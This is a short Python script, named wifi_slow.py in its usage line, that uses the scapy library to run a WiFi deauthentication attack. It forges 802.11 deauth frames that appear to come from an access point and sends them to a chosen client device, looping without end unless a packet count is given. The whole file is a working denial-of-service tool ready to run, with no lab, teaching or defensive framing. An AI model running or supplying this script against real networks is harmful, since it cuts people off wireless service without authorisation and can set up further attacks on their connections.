import sys
import time
from scapy.all import *

def deauth_attack(interface, target_mac, ap_mac, count=0):
    # RadioTap frame must be the first layer for WiFi injection
    pkt = RadioTap() / Dot11(addr1=target_mac, addr2=ap_mac, addr3=ap_mac) / Dot11Deauth(reason=7)
    sent = 0
    print(f"[+] Interface: {interface} | Target: {target_mac} | AP: {ap_mac}")
    
    try:
        while count == 0 or sent < count:
            # sendp handles Layer 2 (Data Link Layer) packets
            sendp(pkt, iface=interface, verbose=False)
            sent += 1
            if sent % 10 == 0: # Print every 10 packets to avoid lag
                print(f"[+] Sent {sent} deauth packets...")
            time.sleep(0.1)
    except KeyboardInterrupt:
        print(f"\n[+] Stopped. Total packets sent: {sent}")

if __name__ == "__main__":
    if len(sys.argv) < 4:
        print("Usage: sudo python3 wifi_slow.py <interface> <target_mac> <ap_mac> [count]")
        sys.exit(1)

    interface = sys.argv[1]
    target_mac = sys.argv[2]
    ap_mac = sys.argv[3]
    count = int(sys.argv[4]) if len(sys.argv) > 4 else 0

    deauth_attack(interface, target_mac, ap_mac, count)